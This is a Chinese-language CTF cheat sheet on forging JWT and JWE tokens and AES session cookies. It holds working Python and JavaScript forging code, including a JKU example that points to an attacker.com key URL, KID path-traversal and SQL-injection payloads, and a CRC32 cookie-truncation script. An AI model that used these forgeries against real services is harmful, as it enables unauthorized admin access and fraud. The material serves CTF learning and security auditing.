# CTF Web - JWT 与 JWE Token 攻击

## 目录
- [算法 None](#algorithm-none)
- [算法混淆（RS256 转 HS256）](#algorithm-confusion-rs256-to-hs256)
- [弱 Secret 暴力破解](#weak-secret-brute-force)
- [未校验签名（Crypto-Cat）](#unverified-signature-crypto-cat)
- [JWK 头注入（Crypto-Cat）](#jwk-header-injection-crypto-cat)
- [JKU 头注入（Crypto-Cat）](#jku-header-injection-crypto-cat)
- [KID 路径穿越（Crypto-Cat）](#kid-path-traversal-crypto-cat)
- [JWT 余额重放（MetaShop 模式）](#jwt-balance-replay-metashop-pattern)
- [公钥暴露时的 JWE Token 伪造（UTCTF 2026）](#jwe-token-forgery-with-exposed-public-key-utctf-2026)
- [AES Cookie 长度字段截断 + CRC32 替换（DefCamp 2018）](#aes-cookie-length-field-truncation--crc32-swap-defcamp-2018)

关于通用认证绕过、访问控制和会话攻击，请参见 [auth-and-access.md](auth-and-access.md)。关于 OAuth/OIDC、SAML、CI/CD 凭据窃取以及基础设施认证攻击，请参见 [auth-infra.md](auth-infra.md)。

## 现代 JWT/JWE 补充（2025/2026）

### 公钥暴露时的 JWE 公钥伪造

如果应用使用 JWE 加密敏感 claim 并暴露公钥（例如通过 JWKS、`/api/key` 或静态配置文件），攻击者就可以用该公钥加密任意 claim 并提交给服务器。如果服务器解密并信任这些 claim 而不做额外校验，那么应用实际上就接受了攻击者签名或加密的状态。

**快速检测：** 寻找 5 段式紧凑 JWE 值（`header.encrypted_key.iv.ciphertext.tag`）以及 `.well-known`、元数据页面、配置文件或应用诊断信息中的公钥端点。

**利用模式：**
1. 获取服务器的公钥
2. 使用 `RSA-OAEP-*` / `A256GCM` 加密伪造的 JSON payload
3. 将 token 作为 cookie/header 发送
4. 验证服务器解密并信任伪造的 claim

### JWT claim 混淆：身份 claim 与授权 claim

一个常见的现代缺陷是：在服务器已经建立认证会话或身份上下文之后，仍信任 token 中的 `email`、`username` 或 `role`。应用可能会将 token claim 与数据库进行比较，但从未将它们重新绑定到实际的用户记录。

**检查：**
- 比较 `sub`、`oid`、`email`、`role` 和 `scope`
- 确保 `sub` 不可变且不受用户控制
- 验证服务器在授予提升权限之前会重新检查数据库或 IdP

### JWT 重放与过期会话接受

当题目允许 JWT 重放时，旧 token 在密码重置、MFA 变更或管理员降级之后仍可被重用。这通常是状态机缺陷，而不是密码学缺陷。

**优先检查点：** 在密码变更时重新签发 token、使之前的 token 失效，并要求短期 access token 配合服务端吊销或 refresh token 轮换。

### KID/JKU/JWK 与 URL 获取的混淆

JWT 伪造的一种现代变体是让服务器从由 token 控制的远程或本地路径获取密钥。服务器随后信任获取到的密钥来校验签名。如果 URL 或路径没有被严格校验，应用就会变成一个 SSRF 到 token 伪造的原语。

**示例模式：**
- `kid` 路径穿越到 `/dev/null` 或可预测的文件
- `jku` 指向攻击者控制的 JWKS 端点
- 内嵌包含攻击者生成密钥材料的 `jwk` 对象

---

## 算法 None
移除签名，在 header 中设置 `"alg": "none"`。

## 算法混淆（RS256 转 HS256）
应用同时接受 RS256 和 HS256，并对两者都使用公钥：
```javascript
const jwt = require('jsonwebtoken');
const publicKey = '-----BEGIN PUBLIC KEY-----\n...\n-----END PUBLIC KEY-----';
const token = jwt.sign({ username: 'admin' }, publicKey, { algorithm: 'HS256' });
```

## 弱 Secret 暴力破解
```bash
flask-unsign --decode --cookie "eyJ..."
hashcat -m 16500 jwt.txt wordlist.txt
```

## 未校验签名（Crypto-Cat）
服务器解码 JWT 但不校验签名。修改 payload 中的 claim，并用原始（未被校验的）签名重新编码：
```python
import jwt, base64, json

token = "eyJ..."
parts = token.split('.')
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
payload['sub'] = 'administrator'
new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
forged = f"{parts[0]}.{new_payload}.{parts[2]}"
```
**关键洞察：** 一些 JWT 库将 `decode()`（不校验）和 `verify()` 函数分开。如果服务器只使用 `decode()`，签名就永远不会被检查。

## JWK 头注入（Crypto-Cat）
服务器接受内嵌在 JWT header 中的 JWK（JSON Web Key）且不做校验。使用攻击者生成的 RSA 密钥签名，并内嵌匹配的公钥：
```python
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
import jwt, base64

private_key = rsa.generate_private_key(65537, 2048, default_backend())
public_numbers = private_key.public_key().public_numbers()

jwk = {
    "kty": "RSA",
    "kid": original_header['kid'],
    "e": base64.urlsafe_b64encode(public_numbers.e.to_bytes((public_numbers.e.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode(),
    "n": base64.urlsafe_b64encode(public_numbers.n.to_bytes((public_numbers.n.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode()
}
forged = jwt.encode({"sub": "administrator"}, private_key, algorithm='RS256', headers={'jwk': jwk})
```
**关键洞察：** 服务器从 token 自身提取公钥，而不是使用存储的密钥。攻击者同时控制密钥和签名。

## JKU 头注入（Crypto-Cat）
服务器从 JKU（JSON Key URL）头指定的 URL 获取公钥，且不做 URL 校验：
```python
# 1. Host JWKS at attacker-controlled URL
jwks = {"keys": [attacker_jwk]}  # POST to webhook.site or attacker server

# 2. Forge token pointing to attacker JWKS
forged = jwt.encode(
    {"sub": "administrator"},
    attacker_private_key,
    algorithm='RS256',
    headers={'jku': 'https://attacker.com/.well-known/jwks.json'}
)
```
**关键洞察：** 将 SSRF 与 token 伪造相结合。服务器发出出站请求以获取密钥，并信任 token 指定的任意 URL。

## KID 路径穿越（Crypto-Cat）
KID（Key ID）头被用于构造密钥查找的文件路径。指向可预测的文件：
```python
# /dev/null returns empty bytes -> HMAC key is empty string
forged = jwt.encode(
    {"sub": "administrator"},
    '',  # Empty string as secret
    algorithm='HS256',
    headers={"kid": "../../../dev/null"}
)
```
**变体：**
- `../../../dev/null` → 空密钥
- `../../../proc/sys/kernel/hostname` → 可预测的密钥内容
- KID 中的 SQL 注入：`' UNION SELECT 'known-secret' --`（如果 KID 查询数据库）

**关键洞察：** KID 本意是选择用于校验的密钥。当它在未净化的情况下被用于文件路径或 SQL 查询时，就变成了注入载体。

## JWT 余额重放（MetaShop 模式）
1. 注册 → 获得带有 balance=$100 的 JWT（保存该 JWT）
2. 购买商品 → 余额降至 $0
3. 用保存的 JWT 替换 cookie（余额回到 $100）
4. 退回所有商品 → 服务器将价格加到 JWT 的 $100 余额上
5. 重复直到余额超过目标价格

**关键洞察：** 服务器在退款计算中信任 JWT 中的余额，却不交叉核对购买历史。

## 公钥暴露时的 JWE Token 伪造（UTCTF 2026）

**模式（Break the Bank）：** 应用使用 JWE（JSON Web Encryption）token 而不是 JWT。RSA 公钥被暴露（例如通过 `/api/key`、`.well-known/jwks.json` 或页面源码）。服务器使用私钥解密 JWE token——攻击者使用公钥加密伪造的 claim。

**与 JWT 的关键区别：** JWE token 是**加密**的（机密性），而不仅仅是签名的。服务器会解密它们。如果你拥有公钥，就可以加密服务器将会信任的任意 claim。

```python
from jwcrypto import jwk, jwe
import json

# 1. Fetch the server's public key
# GET /api/key or extract from JWKS endpoint
public_key_pem = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkq...
-----END PUBLIC KEY-----"""

# 2. Create JWK from public key
key = jwk.JWK.from_pem(public_key_pem.encode())

# 3. Forge claims (e.g., set balance to 999999)
forged_claims = {
    "sub": "attacker",
    "balance": 999999,
    "role": "admin"
}

# 4. Encrypt with server's public key
token = jwe.JWE(
    json.dumps(forged_claims).encode(),
    recipient=key,
    protected=json.dumps({
        "alg": "RSA-OAEP-256",  # or RSA-OAEP, RSA1_5
        "enc": "A256GCM"         # or A128CBC-HS256
    })
)
forged_jwe = token.serialize(compact=True)
# 5. Send forged token as cookie/header
```

**检测：** token 有 5 个由点分隔的 base64url 段（JWE 紧凑格式：header.enckey.iv.ciphertext.tag），而 JWT 有 3 段。暴露 RSA 公钥的端点。

**关键洞察：** JWE 加密 ≠ 认证。如果服务器信任任何它能解密的 token 而不做额外签名校验，那么暴露公钥就使你能够伪造任意 claim。寻找公钥端点，并尝试加密修改后的 payload。

---

## AES Cookie 长度字段截断 + CRC32 替换（DefCamp 2018）

**模式：** 会话 cookie 的形式为 `AES(key¡value÷...¡)+<len>+<CRC32>`。应用解析解密后的 blob 直到 `<len>` 字节，并信任 CRC32 校验和来保证完整性。注册期间攻击者控制明文：在用户名靠前的位置嵌入 `id¡1¡`，缩短 `<len>` 以在该处截断，并针对缩短后的 payload 重新计算 CRC32。反序列化器现在看到的是 `id=1`（admin），并且 CRC32 校验仍然通过，因为 CRC32 不是 MAC。

```python
import struct, zlib, requests, base64

# 1. Register with a username that embeds the target field early.
#    The challenge stores fields as key\xa1value\xf7, AES-encrypts them,
#    then appends a 2-byte length and a 4-byte CRC32.
payload_fields = b"name\xa1attacker\xf7id\xa11\xf7role\xa1user\xf7"
# 2. Grab the encrypted cookie the server set.
sess = requests.Session()
sess.post("http://target/register",
          data={"user": "attacker", "pass": "x", "payload": payload_fields})
cookie = base64.b64decode(sess.cookies["session"])
ct, rest = cookie[:-6], cookie[-6:]          # split off length + CRC32
# 3. Truncate: keep only bytes up to and including "id\xa11\xf7"
truncated_plain = b"name\xa1attacker\xf7id\xa11\xf7"
new_len = struct.pack("<H", len(truncated_plain))
new_crc = struct.pack("<I", zlib.crc32(ct[: len(truncated_plain)]))
forged = base64.b64encode(ct[: len(truncated_plain)] + new_len + new_crc)
sess.cookies["session"] = forged.decode()
print(sess.get("http://target/admin").text)
```

**关键洞察：** CRC32 是校验和，而不是消息认证码——它是线性的，因此在密文中翻转任意比特并重新计算 CRC，就能得到一个仍然“有效”的 cookie。再加上告诉解析器要解码多少字节的长度字段，攻击者可以在任意位置截断（或扩展）明文。审计那些解密后为长度前缀 payload 的 cookie，并留意签名算法：如果它是 `crc32`、`adler32`、`md5`，或任何不是 HMAC/AEAD 的东西，就默认可被伪造。

**参考：** DefCamp CTF Qualification 2018 — Get Admin，writeup 11430
